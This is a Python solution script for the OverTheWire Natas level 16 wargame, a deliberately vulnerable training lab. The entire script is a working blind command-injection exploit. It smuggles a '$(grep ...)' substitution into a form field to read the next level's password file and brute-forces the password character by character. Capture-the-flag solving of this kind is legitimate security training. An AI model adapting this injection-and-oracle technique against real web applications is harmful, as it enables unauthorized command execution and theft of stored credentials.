import requests
import string
from concurrent.futures import ThreadPoolExecutor, as_completed

URL = "http://natas16.natas.labs.overthewire.org"
AUTH = ("natas16", "<password>")
CHARACTERS = string.ascii_lowercase + string.ascii_uppercase + string.digits
MARKER_WORD = "apple"

def oracle(condition):
    r = requests.post(URL, auth=AUTH, data={"needle": f"$(grep ^{condition} /etc/natas_webpass/natas17)", "submit": "submit"})
    return MARKER_WORD in r.text

def guess_password(password):
    for c in CHARACTERS:
        guess = password + c
        print(f"Guessing: {guess}")
        if oracle(guess) == False:
            print(f"New best guess: {guess}")
            return guess
    print("RAN OUT OF CHARACTERS TO GUESS")


def brute_force():
    password = ""
    index = 0
    while True:
        if guess := guess_password(password):
            password = guess
            index += 1
            continue
        break
    print(f"Password: {password}")

brute_force()
